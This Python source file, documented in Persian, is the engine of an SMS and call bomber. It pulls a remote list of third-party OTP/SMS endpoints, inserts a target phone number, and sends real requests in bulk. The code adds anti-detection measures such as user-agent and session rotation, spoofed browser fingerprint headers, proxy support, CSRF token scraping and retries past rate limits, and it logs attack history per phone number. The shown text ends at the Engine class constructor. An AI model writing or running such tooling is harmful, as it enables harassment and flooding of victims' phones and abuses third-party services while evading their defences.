#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
engine.py — موتور اسمس‌بمبر (SMS / Call bomber engine)
=====================================================

مسئولیت‌ها:
    * دریافت، اعتبارسنجی و کش‌کردن فهرست سرویس‌ها از GitHub (با fallback به کش آفلاین)
    * مدیریت و فیلترکردن سرویس‌ها (sms / call / دسته‌بندی / legacy / disabled)
    * ساخت و ارسال درخواست‌های واقعی با همهٔ حالت‌های بدنه (json / form / raw / query)
    * جای‌گذاری امن شماره در توکن‌های مستندشده و تازه‌سازی توکن‌های CSRF
    * لایهٔ ضدشناسایی: چرخش UA و کلاینت، هدرهای مرورگری، کوکی‌جار مستقل،
      محدودیت هم‌زمانی per-host، تأخیر تصادفی، توزیع بار
    * تلاش مجدد هوشمند، طبقه‌بندی خطا، تشخیص شکست در بدنهٔ پاسخ
    * تست سلامت سرویس‌ها پیش از حمله
    * ثبت تاریخچه و آمار در SQLite

هیچ رابط کاربری در این فایل وجود ندارد. همهٔ عملکردها از طریق کلاس Engine
با امضای ثابت و مستند در اختیار main.py قرار می‌گیرند.

نیازمندی: Python 3.10+ و یکی از کتابخانه‌های httpx یا requests.
"""

from __future__ import annotations

import json
import logging
import os
import random
import re
import sqlite3
import threading
import time
import uuid as _uuid
from concurrent.futures import ThreadPoolExecutor, as_completed
from contextlib import contextmanager
from dataclasses import dataclass, field
from datetime import datetime, timezone
from pathlib import Path
from typing import Any, Callable, Iterable, Iterator, Mapping, MutableMapping, Sequence
from urllib.parse import urlparse

try:  # ترجیح: httpx (HTTP/2، کنترل کامل تایم‌اوت)
    import httpx  # type: ignore
except Exception:  # pragma: no cover
    httpx = None  # type: ignore

try:  # جایگزین: requests
    import requests  # type: ignore
except Exception:  # pragma: no cover
    requests = None  # type: ignore

if httpx is None and requests is None:  # pragma: no cover
    raise RuntimeError("یکی از کتابخانه‌های httpx یا requests لازم است: pip install httpx")

__all__ = [
    "Engine",
    "EngineConfig",
    "ServiceEndpoint",
    "SendResult",
    "AttackReport",
    "EngineError",
    "ServiceFetchError",
    "ServiceFormatError",
    "ServiceNotFoundError",
    "InvalidPhoneError",
    "TransportError",
    "normalize_phone",
    "format_phone",
    "DEFAULT_SERVICES_URL",
    "DEFAULT_TEST_PHONE",
]

LOG = logging.getLogger("smsbomber.engine")
LOG.addHandler(logging.NullHandler())

DEFAULT_SERVICES_URL = (
    "https://raw.githubusercontent.com/mahdiyar290/servic45es7161/refs/heads/main/services.json"
)
DEFAULT_TEST_PHONE = "09121234567"

DEFAULT_EXPECT: frozenset[int] = frozenset({200, 201, 202, 204})
RETRY_STATUS: frozenset[int] = frozenset({408, 425, 429, 500, 502, 503, 504})
PHONE_FORMATS: frozenset[str] = frozenset({"phone", "phone_zero", "phone_full", "phone_plus"})
SERVICE_TYPES: frozenset[str] = frozenset({"sms", "call"})
HTTP_METHODS: frozenset[str] = frozenset({"GET", "POST", "PUT", "PATCH", "DELETE", "HEAD"})

_UA_POOL: tuple[tuple[str, str], ...] = (
    ("131", "Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36"),
    ("130", "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Mobile Safari/537.36"),
    ("129", "Mozilla/5.0 (Linux; Android 13; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Mobile Safari/537.36"),
    ("128", "Mozilla/5.0 (Linux; Android 13; Redmi Note 12) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Mobile Safari/537.36"),
    ("127", "Mozilla/5.0 (Linux; Android 12; SM-A525F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Mobile Safari/537.36"),
    ("126", "Mozilla/5.0 (Linux; Android 12; CPH2219) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Mobile Safari/537.36"),
)

_ACCEPT_LANGS = (
    "fa-IR,fa;q=0.9,en-US;q=0.8,en;q=0.7",
    "fa-IR,fa;q=0.9,en;q=0.8",
    "fa,en-US;q=0.9,en;q=0.8",
    "fa-IR,fa;q=0.8,en-US;q=0.6,en;q=0.5",
)

_PLACEHOLDER_RE = re.compile(r"\{(phone_zero|phone_full|phone_plus|phone|uuid)\}")
_TOKEN_FIELD_RE = re.compile(r"(csrf|nonce|^_?token$|^digits$|verificationtoken)", re.I)
_CSRF_HINT_RE = re.compile(r"(csrf|token|nonce|rotate|refresh)", re.I)
_CSRF_PATTERNS: tuple[re.Pattern[str], ...] = tuple(
    re.compile(p, re.I | re.S)
    for p in (
        r'"digits_nonce"\s*:\s*"([A-Za-z0-9_\-]{6,80})"',
        r'digits_nonce["\']?\s*[:=]\s*["\']([A-Za-z0-9_\-]{6,80})',
        r'name=["\']digits["\'][^>]{0,80}?value=["\']([A-Za-z0-9_\-]{6,80})',
        r'value=["\']([A-Za-z0-9_\-]{6,80})["\'][^>]{0,80}?name=["\']digits["\']',
        r'name=["\']_token["\'][^>]{0,80}?value=["\']([^"\']{8,160})',
        r'name=["\']__RequestVerificationToken["\'][^>]{0,80}?value=["\']([^"\']{8,200})',
        r'"csrf[_-]?token"\s*:\s*"([^"]{8,160})"',
    )
)

_BODY_FAIL_RE = re.compile(
    r'"(?:success|ok|isSuccess)"\s*:\s*(?:false|0|"false"|"error"|"failed")'
    r'|"(?:error|errors)"\s*:\s*(?:"[^"]+"|\[|\{)'
    r'|(?:too many requests|rate.?limit|try again later|blocked|invalid (?:phone|number))'
    r"|(?:نامعتبر|مسدود|تلاش مجدد|تعداد درخواست)",
    re.I,
)

_IP_RE = re.compile(r"\D")


# --------------------------------------------------------------------------- #
# خطاها
# --------------------------------------------------------------------------- #
class EngineError(Exception):
    """ریشهٔ همهٔ خطاهای موتور."""


class ServiceFetchError(EngineError):
    """دریافت فهرست سرویس‌ها از راه دور و کش شکست خورد."""


class ServiceFormatError(EngineError):
    """ساختار یک سرویس در services.json نامعتبر است."""


class ServiceNotFoundError(EngineError):
    """سرویس درخواستی وجود ندارد."""


class InvalidPhoneError(EngineError, ValueError):
    """شمارهٔ موبایل نامعتبر است."""


class TransportError(EngineError):
    """خطای لایهٔ انتقال (شبکه/تایم‌اوت/اتصال)."""


# --------------------------------------------------------------------------- #
# شمارهٔ موبایل
# --------------------------------------------------------------------------- #
def normalize_phone(raw: str) -> str:
    """
    شماره را به شکل استاندارد ۱۰ رقمی بدون صفر تبدیل می‌کند (9121234567).

    ورودی‌های پذیرفته‌شده: 09121234567، 9121234567، +989121234567،
    989121234567، 00989121234567، و هر ترکیبی با فاصله/خط تیره/پرانتز.
    """
    if raw is None:
        raise InvalidPhoneError("شماره خالی است")
    digits = _IP_RE.sub("", str(raw))
    if digits.startswith("0098"):
        digits = digits[4:]
    elif len(digits) == 12 and digits.startswith("98"):
        digits = digits[2:]
    if len(digits) == 11 and digits.startswith("0"):
        digits = digits[1:]
    if len(digits) != 10 or not digits.startswith("9"):
        raise InvalidPhoneError(f"شمارهٔ موبایل نامعتبر است: {raw!r}")
    return digits


def format_phone(raw: str) -> dict[str, str]:
    """همهٔ نمایش‌های مجاز شماره را برمی‌گرداند (کلیدها همان توکن‌های services.json)."""
    digits = normalize_phone(raw)
    return {
        "phone": digits,
        "phone_zero": "0" + digits,
        "phone_full": "98" + digits,
        "phone_plus": "+98" + digits,
    }


def _subst(text: str, mapping: Mapping[str, str]) -> str:
    return _PLACEHOLDER_RE.sub(lambda m: str(mapping[m.group(1)]), text)


def _deep_subst(value: Any, mapping: Mapping[str, str]) -> Any:
    if isinstance(value, str):
        return _subst(value, mapping)
    if isinstance(value, Mapping):
        return {k: _deep_subst(v, mapping) for k, v in value.items()}
    if isinstance(value, (list, tuple)):
        return [_deep_subst(v, mapping) for v in value]
    return value


# --------------------------------------------------------------------------- #
# پیکربندی
# --------------------------------------------------------------------------- #
def _default_home() -> Path:
    env = os.environ.get("SMS_BOMBER_HOME")
    return Path(env) if env else Path.home() / ".smsbomber"


@dataclass(slots=True)
class EngineConfig:
    """
    تنظیمات موتور. همهٔ مقادیر پیش‌فرض برای «کار کردن بدون پیکربندی» انتخاب شده‌اند.
    """

    services_url: str = DEFAULT_SERVICES_URL
    home_dir: Path = field(default_factory=_default_home)

    cache_ttl: int = 1800          # ثانیه؛ در هر اجرا یک‌بار refresh اجباری انجام می‌شود
    fetch_timeout: float = 15.0

    concurrency: int = 12          # کل کارهای هم‌زمان
    per_host_concurrency: int = 2  # سقف هم‌زمانی روی یک دامنه
    timeout: float = 12.0
    connect_timeout: float = 6.0
    retries: int = 1
    backoff_base: float = 0.6
    backoff_max: float = 6.0

    delay_min: float = 0.0         # فاصلهٔ تصادفی بین ارسال‌ها (ثانیه)
    delay_max: float = 0.25

    stealth: int = 1               # 0 = هدر خام سرویس، 1 = تکمیل هدر، 2 = چرخش کامل UA
    session_requests: int = 25     # چرخش کلاینت/کوکی بعد از این تعداد درخواست
    strict_body_check: bool = True
    max_snippet: int = 320
    verify_tls: bool = True
    proxies: tuple[str, ...] = ()
    user_agent: str | None = None

    @property
    def cache_file(self) -> Path:
        return self.home_dir / "services.cache.json"

    @property
    def db_file(self) -> Path:
        return self.home_dir / "history.db"

    def ensure_dirs(self) -> None:
        self.home_dir.mkdir(parents=True, exist_ok=True)


# --------------------------------------------------------------------------- #
# مدل سرویس
# --------------------------------------------------------------------------- #
@dataclass(frozen=True, slots=True)
class ServiceEndpoint:
    """یک سرویس خوانده‌شده و اعتبارسنجی‌شده از services.json."""

    id: str
    name: str
    category: str
    type: str
    method: str
    url: str
    headers: Mapping[str, str]
    params: Mapping[str, Any]
    body: Any
    form: Mapping[str, Any]
    phone_format: str
    expect: frozenset[int]
    enabled: bool
    legacy: bool
    verified: bool
    source: str
    note: str

    @property
    def host(self) -> str:
        return urlparse(self.url).netloc.lower()

    @property
    def body_kind(self) -> str:
        if isinstance(self.body, Mapping) and self.body:
            return "json"
        if isinstance(self.body, str) and self.body.strip():
            return "raw"
        if self.form:
            return "form"
        return "none"

    def as_dict(self) -> dict[str, Any]:
        return {
            "id": self.id,
            "name": self.name,
            "category": self.category,
            "type": self.type,
            "method": self.method,
            "url": self.url,
            "phone_format": self.phone_format,
            "enabled": self.enabled,
            "legacy": self.legacy,
            "verified": self.verified,
            "source": self.source,
            "note": self.note,
        }

    @classmethod
    def from_mapping(cls, raw: Mapping[str, Any]) -> "ServiceEndpoint":
        def need(key: str) -> str:
            val = raw.get(key)
            if not isinstance(val, str) or not val.strip():
                raise ServiceFormatError(f"فیلد «{key}» نامعتبر است: {raw.get('id')!r}")
            return val.strip()

        sid = need("id")
        url = need("url")
        if not url.startswith(("http://", "https://")):
            raise ServiceFormatError(f"URL نامعتبر برای {sid}: {url}")

        method = str(raw.get("method") or "POST").strip().upper()
        if method not in HTTP_METHODS:
            raise ServiceFormatError(f"متد نامعتبر برای {sid}: {method}")

        stype = str(raw.get("type") or "sms").strip().lower()
        if stype not in SERVICE_TYPES:
            stype = "sms"

        pfmt = str(raw.get("phone_format") or "phone").strip()
        if pfmt not in PHONE_FORMATS:
            pfmt = "phone"

        headers_raw = raw.get("headers") or {}
        headers = {
            str(k): str(v) for k, v in headers_raw.items()
        } if isinstance(headers_raw, Mapping) else {}

        params_raw = raw.get("params") or {}
        params = dict(params_raw) if isinstance(params_raw, Mapping) else {}

        form_raw = raw.get("form") or {}
        form = dict(form_raw) if isinstance(form_raw, Mapping) else {}

        body = raw.get("body")
        if body is not None and not isinstance(body, (Mapping, str, list)):
            body = str(body)
        if isinstance(body, Mapping) and not body:
            body = None

        expect_raw = raw.get("expect")
        try:
            expect = frozenset(int(x) for x in expect_raw) if expect_raw else DEFAULT_EXPECT
        except (TypeError, ValueError):
            expect = DEFAULT_EXPECT
        if not expect:
            expect = DEFAULT_EXPECT

        return cls(
            id=sid,
            name=str(raw.get("name") or sid).strip() or sid,
            category=str(raw.get("category") or "misc").strip() or "misc",
            type=stype,
            method=method,
            url=url,
            headers=headers,
            params=params,
            body=body,
            form=form,
            phone_format=pfmt,
            expect=expect,
            enabled=bool(raw.get("enabled", True)),
            legacy=bool(raw.get("legacy", False)),
            verified=bool(raw.get("verified", True)),
            source=str(raw.get("source") or ""),
            note=str(raw.get("note") or ""),
        )


# --------------------------------------------------------------------------- #
# نتیجه
# --------------------------------------------------------------------------- #
@dataclass(slots=True)
class SendResult:
    """نتیجهٔ ارسال به یک سرویس."""

    service_id: str
    service_name: str
    type: str
    ok: bool
    status: int | None = None
    latency_ms: int = 0
    attempts: int = 1
    error: str | None = None
    snippet: str = ""

    def as_dict(self) -> dict[str, Any]:
        return {
            "service_id": self.service_id,
            "service_name": self.service_name,
            "type": self.type,
            "ok": self.ok,
            "status": self.status,
            "latency_ms": self.latency_ms,
            "attempts": self.attempts,
            "error": self.error,
            "snippet": self.snippet,
        }


@dataclass(slots=True)
class AttackReport:
    """خلاصهٔ یک عملیات ارسال (یک شماره)."""

    phone: str
    batch_id: str
    started_at: str
    finished_at: str | None = None
    results: list[SendResult] = field(default_factory=list)
    cancelled: bool = False

    @property
    def total(self) -> int:
        return len(self.results)

    @property
    def ok_count(self) -> int:
        return sum(1 for r in self.results if r.ok)

    @property
    def fail_count(self) -> int:
        return self.total - self.ok_count

    @property
    def success_rate(self) -> float:
        return round(100.0 * self.ok_count / self.total, 2) if self.total else 0.0

    def as_dict(self) -> dict[str, Any]:
        return {
            "phone": self.phone,
            "batch_id": self.batch_id,
            "started_at": self.started_at,
            "finished_at": self.finished_at,
            "cancelled": self.cancelled,
            "total": self.total,
            "ok": self.ok_count,
            "failed": self.fail_count,
            "success_rate": self.success_rate,
            "results": [r.as_dict() for r in self.results],
        }


# --------------------------------------------------------------------------- #
# مخزن سرویس‌ها (دریافت + کش)
# --------------------------------------------------------------------------- #
class _ServiceRepository:
    """دریافت، کش و پارس فهرست سرویس‌ها. هیچ‌جای دیگر اطلاعات سرویس هاردکد نیست."""

    def __init__(self, config: EngineConfig) -> None:
        self._cfg = config
        self._lock = threading.RLock()
        self._services: tuple[ServiceEndpoint, ...] = ()
        self._meta: dict[str, Any] = {}
        self._loaded_at: float | None = None
        self._rejected: list[str] = []
        self._last_error: str | None = None

    # ----------------------------- عمومی ----------------------------- #
    @property
    def last_error(self) -> str | None:
        return self._last_error

    @property
    def rejected(self) -> tuple[str, ...]:
        return tuple(self._rejected)

    @property
    def meta(self) -> dict[str, Any]:
        return dict(self._meta)

    @property
    def loaded_at(self) -> float | None:
        return self._loaded_at

    def services(self) -> tuple[ServiceEndpoint, ...]:
        self._ensure_loaded()
        return self._services

    def get(self, service_id: str) -> ServiceEndpoint:
        self._ensure_loaded()
        for svc in self._services:
            if svc.id == service_id:
                return svc
        raise ServiceNotFoundError(f"سرویس یافت نشد: {service_id}")

    def refresh(self, force: bool = False) -> int:
        """فهرست را تازه می‌کند؛ در خطا به کش برمی‌گردد. تعداد سرویس بارگذاری‌شده."""
        with self._lock:
            fresh = self._loaded_at is not None and (time.time() - self._loaded_at) < self._cfg.cache_ttl
            if fresh and not force:
                return len(self._services)

            payload: str | None = None
            source = "remote"
            try:
                payload = self._download()
            except Exception as exc:  # noqa: BLE001
                self._last_error = f"{type(exc).__name__}: {exc}"
                LOG.warning("دریافت آنلاین ناموفق بود، تلاش برای کش: %s", self._last_error)
                payload = self._read_cache()
                source = "cache"
                if payload is None:
                    raise ServiceFetchError(
                        "دریافت services.json ناموفق بود و کش محلی موجود نیست: " + self._last_error
                    ) from exc
            else:
                self._write_cache(payload)

            services, meta, rejected = self._parse(payload)
            if not services:
                cached = self._read_cache()
                if cached and cached != payload:
                    services, meta, rejected = self._parse(cached)
                    source = "cache"

            self._services = services
            self._meta = meta
            self._rejected = rejected
            self._loaded_at = time.time()
            if source == "remote":
                self._last_error = None
            LOG.info("سرویس‌ها بارگذاری شد: %d (منبع=%s، ردشده=%d)", len(services), source, len(rejected))
            return len(services)

    # ----------------------------- داخلی ----------------------------- #
    def _ensure_loaded(self) -> None:
        if self._loaded_at is not None:
            return
        with self._lock:
            if self._loaded_at is not None:
                return
            # هر اجرا: یک‌بار تلاش آنلاین؛ در نبود اینترنت از کش.
            self.refresh(force=True)

    def _download(self) -> str:
        headers = {
            "Accept": "application/json, text/plain, */*",
            "Accept-Language": "en-US,en;q=0.9,fa;q=0.8",
            "Cache-Control": "no-cache",
            "User-Agent": _UA_POOL[0][1],
        }
        cond = self._cache_conditions()
        headers.update(cond)
        timeout = self._cfg.fetch_timeout

        if httpx is not None:
            with httpx.Client(follow_redirects=True, timeout=timeout, verify=self._cfg.verify_tls) as c:
                resp = c.get(self._cfg.services_url, headers=headers)
        else:  # pragma: no cover
            resp = requests.get(  # type: ignore[union-attr]
                self._cfg.services_url, headers=headers, timeout=timeout, verify=self._cfg.verify_tls
            )
        if resp.status_code == 304:
            cached = self._read_cache()
            if cached is not None:
                return cached
        if resp.status_code >= 400:
            raise ServiceFetchError(f"HTTP {resp.status_code}")
        text = resp.text
        if not text or not text.strip():
            raise ServiceFetchError("پاسخ خالی بود")
        return text

    def _cache_conditions(self) -> dict[str, str]:
        data = self._read_cache_doc()
        out: dict[str, str] = {}
        if isinstance(data, dict):
            if data.get("etag"):
                out["If-None-Match"] = str(data["etag"])
            if data.get("last_modified"):
                out["If-Modified-Since"] = str(data["last_modified"])
        return out

    def _read_cache_doc(self) -> dict[str, Any] | None:
        try:
            with self._cfg.cache_file.open("r", encoding="utf-8") as fh:
                doc = json.load(fh)
            return doc if isinstance(doc, dict) else None
        except (OSError, json.JSONDecodeError):
            return None

    def _read_cache(self) -> str | None:
        doc = self._read_cache_doc()
        if not doc:
            return None
        payload = doc.get("payload")
        return payload if isinstance(payload, str) and payload.strip() else None

    def _write_cache(self, payload: str) -> None:
        try:
            self._cfg.ensure_dirs()
            tmp = self._cfg.cache_file.with_suffix(".tmp")
            doc = {"fetched_at": time.time(), "payload": payload}
            with tmp.open("w", encoding="utf-8") as fh:
                json.dump(doc, fh, ensure_ascii=False)
            os.replace(tmp, self._cfg.cache_file)
        except OSError as exc:  # noqa: BLE001
            LOG.warning("نوشتن کش ناموفق بود: %s", exc)

    def _parse(self, payload: str) -> tuple[tuple[ServiceEndpoint, ...], dict[str, Any], list[str]]:
        try:
            doc = json.loads(payload)
        except json.JSONDecodeError as exc:
            raise ServiceFetchError(f"JSON نامعتبر: {exc}") from exc
        if not isinstance(doc, Mapping):
            raise ServiceFetchError("ساختار ریشه باید آبجکت باشد")

        raw_services = doc.get("services")
        if not isinstance(raw_services, list):
            raise ServiceFetchError("کلید services باید آرایه باشد")

        meta = doc.get("meta") if isinstance(doc.get("meta"), Mapping) else {}
        seen: set[str] = set()
        parsed: list[ServiceEndpoint] = []
        rejected: list[str] = []

        for item in raw_services:
            if not isinstance(item, Mapping):
                rejected.append("غیرآبجکت")
                continue
            try:
                svc = ServiceEndpoint.from_mapping(item)
            except ServiceFormatError as exc:
                rejected.append(str(exc))
                continue
            if svc.id in seen:
                rejected.append(f"id تکراری: {svc.id}")
                continue
            seen.add(svc.id)
            parsed.append(svc)

        return tuple(parsed), dict(meta), rejected


# --------------------------------------------------------------------------- #
# پایگاه داده
# --------------------------------------------------------------------------- #
class _Database:
    """تاریخچه و سلامت سرویس‌ها در SQLite."""

    _SCHEMA = """
    CREATE TABLE IF NOT EXISTS sends (
        id          INTEGER PRIMARY KEY AUTOINCREMENT,
        ts          REAL    NOT NULL,
        batch_id    TEXT    NOT NULL,
        phone       TEXT    NOT NULL,
        service_id  TEXT    NOT NULL,
        service_name TEXT   NOT NULL,
        type        TEXT    NOT NULL,
        ok          INTEGER NOT NULL,
        status      INTEGER,
        latency_ms  INTEGER NOT NULL DEFAULT 0,
        attempts    INTEGER NOT NULL DEFAULT 1,
        error       TEXT
    );
    CREATE INDEX IF NOT EXISTS idx_sends_ts ON sends(ts);
    CREATE INDEX IF NOT EXISTS idx_sends_phone ON sends(phone);
    CREATE INDEX IF NOT EXISTS idx_sends_service ON sends(service_id);

    CREATE TABLE IF NOT EXISTS service_health (
        service_id    TEXT PRIMARY KEY,
        last_test_ts  REAL,
        last_ok       INTEGER,
        last_status   INTEGER,
        success_count INTEGER NOT NULL DEFAULT 0,
        fail_count    INTEGER NOT NULL DEFAULT 0,
        total_latency INTEGER NOT NULL DEFAULT 0
    );
    """

    def __init__(self, path: Path) -> None:
        self._lock = threading.RLock()
        path.parent.mkdir(parents=True, exist_ok=True)
        self._conn = sqlite3.connect(str(path), check_same_thread=False, timeout=15.0)
        self._conn.row_factory = sqlite3.Row
        with self._lock:
            self._conn.execute("PRAGMA journal_mode=WAL")
            self._conn.execute("PRAGMA synchronous=NORMAL")
            self._conn.executescript(self._SCHEMA)
            self._conn.commit()

    def close(self) -> None:
        with self._lock:
            try:
                self._conn.close()
            except sqlite3.Error:
                pass

    def record_send(self, batch_id: str, phone: str, result: SendResult) -> None:
        with self._lock:
            self._conn.execute(
                "INSERT INTO sends (ts, batch_id, phone, service_id, service_name, type, ok, status, latency_ms, attempts, error)"
                " VALUES (?,?,?,?,?,?,?,?,?,?,?)",
                (
                    time.time(), batch_id, phone, result.service_id, result.service_name,
                    result.type, int(result.ok), result.status, result.latency_ms,
                    result.attempts, result.error,
                ),
            )
            self._conn.commit()

    def record_health(self, result: SendResult) -> None:
        with self._lock:
            self._conn.execute(
                "INSERT INTO service_health (service_id, last_test_ts, last_ok, last_status, success_count, fail_count, total_latency)"
                " VALUES (?,?,?,?,?,?,?)"
                " ON CONFLICT(service_id) DO UPDATE SET"
                " last_test_ts=excluded.last_test_ts,"
                " last_ok=excluded.last_ok,"
                " last_status=excluded.last_status,"
                " success_count=service_health.success_count+excluded.success_count,"
                " fail_count=service_health.fail_count+excluded.fail_count,"
                " total_latency=service_health.total_latency+excluded.total_latency",
                (
                    result.service_id, time.time(), int(result.ok), result.status,
                    int(result.ok), int(not result.ok), result.latency_ms,
                ),
            )
            self._conn.commit()

    def history(
        self,
        limit: int = 100,
        phone: str | None = None,
        service_id: str | None = None,
        since: float | None = None,
    ) -> list[dict[str, Any]]:
        sql = "SELECT * FROM sends WHERE 1=1"
        args: list[Any] = []
        if phone:
            sql += " AND phone = ?"
            args.append(phone)
        if service_id:
            sql += " AND service_id = ?"
            args.append(service_id)
        if since:
            sql += " AND ts >= ?"
            args.append(since)
        sql += " ORDER BY id DESC LIMIT ?"
        args.append(max(1, int(limit)))
        with self._lock:
            rows = self._conn.execute(sql, args).fetchall()
        return [dict(r) for r in rows]

    def stats(self) -> dict[str, Any]:
        with self._lock:
            total = self._conn.execute("SELECT COUNT(*) FROM sends").fetchone()[0]
            ok = self._conn.execute("SELECT COUNT(*) FROM sends WHERE ok=1").fetchone()[0]
            by_type = {
                r["type"]: {"total": r["n"], "ok": r["o"]}
                for r in self._conn.execute(
                    "SELECT type, COUNT(*) n, SUM(ok) o FROM sends GROUP BY type"
                ).fetchall()
            }
            worst = [
                dict(r) for r in self._conn.execute(
                    "SELECT service_id, service_name, COUNT(*) fails FROM sends"
                    " WHERE ok=0 GROUP BY service_id ORDER BY fails DESC LIMIT 10"
                ).fetchall()
            ]
        return {
            "total": total,
            "ok": ok,
            "failed": total - ok,
            "success_rate": round(100.0 * ok / total, 2) if total else 0.0,
            "by_type": by_type,
            "worst_services": worst,
        }

    def health_all(self) -> list[dict[str, Any]]:
        with self._lock:
            rows = self._conn.execute("SELECT * FROM service_health ORDER BY last_test_ts DESC").fetchall()
        out = []
        for r in rows:
            d = dict(r)
            n = d["success_count"] + d["fail_count"]
            d["avg_latency_ms"] = round(d["total_latency"] / n) if n else 0
            out.append(d)
        return out

    def health(self, service_id: str) -> dict[str, Any] | None:
        with self._lock:
            row = self._conn.execute(
                "SELECT * FROM service_health WHERE service_id = ?", (service_id,)
            ).fetchone()
        if row is None:
            return None
        d = dict(row)
        n = d["success_count"] + d["fail_count"]
        d["avg_latency_ms"] = round(d["total_latency"] / n) if n else 0
        return d


# --------------------------------------------------------------------------- #
# لایهٔ انتقال
# --------------------------------------------------------------------------- #
@dataclass(slots=True)
class _Response:
    status: int
    text: str
    headers: Mapping[str, str]


class _Transport:
    """کلاینت HTTP با چرخش session/کوکی و پراکسی اختیاری."""

    def __init__(self, cfg: EngineConfig) -> None:
        self._cfg = cfg
        self._local = threading.local()
        self._clients: list[Any] = []
        self._lock = threading.Lock()
        self._backend = "httpx" if httpx is not None else "requests"

    # ------------------------------ ساخت ------------------------------ #
    def _proxy(self) -> str | None:
        return random.choice(self._cfg.proxies) if self._cfg.proxies else None

    def _build(self) -> Any:
        proxy = self._proxy()
        if self._backend == "httpx":
            kw: dict[str, Any] = {
                "follow_redirects": True,
                "verify": self._cfg.verify_tls,
                "timeout": httpx.Timeout(self._cfg.timeout, connect=self._cfg.connect_timeout),
            }
            if proxy:
                kw["proxy"] = proxy
            try:
                return httpx.Client(http2=True, **kw)
            except Exception:  # h2 نصب نیست یا نسخهٔ قدیمی
                try:
                    return httpx.Client(**kw)
                except TypeError:
                    kw.pop("proxy", None)
                    if proxy:
                        kw["proxies"] = proxy
                    return httpx.Client(**kw)
        session = requests.Session()  # type: ignore[union-attr]
        session.verify = self._cfg.verify_tls
        session.headers.clear()
        if proxy:
            session.proxies = {"http": proxy, "https": proxy}
        return session

    def _client(self) -> Any:
        state = getattr(self._local, "state", None)
        if state is None or state["count"] >= self._cfg.session_requests:
            if state is not None:
                self._retire(state["client"])
            client = self._build()
            state = {"client": client, "count": 0}
            self._local.state = state
            with self._lock:
                self._clients.append(client)
        state["count"] += 1
        return state["client"]

    def _retire(self, client: Any) -> None:
        with self._lock:
            if client in self._clients:
                self._clients.remove(client)
        try:
            client.close()
        except Exception:  # noqa: BLE001
            pass

    def close(self) -> None:
        with self._lock:
            clients = list(self._clients)
            self._clients.clear()
        for c in clients:
            try:
                c.close()
            except Exception:  # noqa: BLE001
                pass
        self._local = threading.local()

    # ------------------------------ ارسال ------------------------------ #
    def request(
        self,
        method: str,
        url: str,
        *,
        headers: Mapping[str, str],
        params: Mapping[str, Any] | None,
        payload: Any,
        body_kind: str,
    ) -> _Response:
        client = self._client()
        timeout = self._cfg.timeout
        kwargs: dict[str, Any] = {"headers": dict(headers)}
        if params:
            kwargs["params"] = dict(params)

        try:
            if self._backend == "httpx":
                kwargs["timeout"] = httpx.Timeout(timeout, connect=self._cfg.connect_timeout)
                if body_kind == "json":
                    kwargs["json"] = payload
                elif body_kind == "form":
                    kwargs["data"] = payload
                elif body_kind == "raw":
                    kwargs["content"] = str(payload).encode("utf-8")
                resp = client.request(method, url, **kwargs)
                text = _safe_text(resp)
                return _Response(resp.status_code, text, dict(resp.headers))
            else:  # pragma: no cover
                kwargs["timeout"] = (self._cfg.connect_timeout, timeout)
                kwargs["allow_redirects"] = True
                if body_kind == "json":
                    kwargs["json"] = payload
                elif body_kind == "form":
                    kwargs["data"] = payload
                elif body_kind == "raw":
                    kwargs["data"] = str(payload).encode("utf-8")
                resp = client.request(method, url, **kwargs)
                text = _safe_text(resp)
                return _Response(resp.status_code, text, dict(resp.headers))
        except Exception as exc:  # noqa: BLE001
            raise TransportError(f"{type(exc).__name__}: {exc}") from exc


def _safe_text(resp: Any) -> str:
    try:
        text = resp.text
        if isinstance(text, str):
            return text
    except Exception:  # noqa: BLE001
        pass
    try:
        return bytes(resp.content[:4096]).decode("utf-8", errors="replace")
    except Exception:  # noqa: BLE001
        return ""


# --------------------------------------------------------------------------- #
# هدرهای ضدشناسایی
# --------------------------------------------------------------------------- #
def _stealth_headers(base: Mapping[str, str], cfg: EngineConfig) -> dict[str, str]:
    """هدر سرویس را حفظ می‌کند و شکاف‌های انگشت‌نگاری مرورگر را پر می‌کند."""
    headers = {k: v for k, v in base.items()}
    lowered = {k.lower() for k in headers}
    level = max(0, min(2, cfg.stealth))

    ua = headers.get("User-Agent")
    if cfg.user_agent:
        ua = cfg.user_agent
        headers["User-Agent"] = ua
    elif level >= 2 or not ua:
        ua = random.choice(_UA_POOL)[1]
        headers["User-Agent"] = ua

    def put(name: str, value: str) -> None:
        if name.lower() not in lowered:
            headers[name] = value

    put("Accept-Language", random.choice(_ACCEPT_LANGS))
    put("Accept-Encoding", "gzip, deflate")
    put("Cache-Control", "no-cache")
    put("Pragma", "no-cache")
    put("DNT", "1")
    put("Sec-Fetch-Site", "same-site")
    put("Sec-Fetch-Mode", "cors")
    put("Sec-Fetch-Dest", "empty")
    put("X-Requested-With", "XMLHttpRequest")

    if level >= 1 and "sec-ch-ua" not in lowered:
        major = next((v for v, u in _UA_POOL if u == ua), random.choice(_UA_POOL)[0])
        headers["sec-ch-ua"] = (
            f'"Chromium";v="{major}", "Not(A:Brand";v="24", "Google Chrome";v="{major}"'
        )
        headers["sec-ch-ua-mobile"] = "?1"
        headers["sec-ch-ua-platform"] = '"Android"'
    return headers


def _body_failed(text: str) -> bool:
    return bool(text) and bool(_BODY_FAIL_RE.search(text))


def _snippet(text: str, limit: int) -> str:
    if not text:
        return ""
    clean = re.sub(r"\s+", " ", text).strip()
    return clean[:limit]


# --------------------------------------------------------------------------- #
# موتور
# --------------------------------------------------------------------------- #
class Engine:
    """
    موتور اصلی. نمونه‌سازی سبک است؛ بارگذاری سرویس‌ها تنبل (lazy) انجام می‌شود.

    نمونهٔ استفاده::

        with Engine() as eng:
            report = eng.send_sms("09121234567", rounds=1, shuffle=True)
            print(report.ok_count, "/", report.total)
    """

    def __init__(
        self,
        config: EngineConfig | None = None,
        *,
        on_event: Callable[[str, dict[str, Any]], None] | None = None,
    ) -> None:
        self.config = config or EngineConfig()
        self.config.ensure_dirs()
        self._on_event = on_event
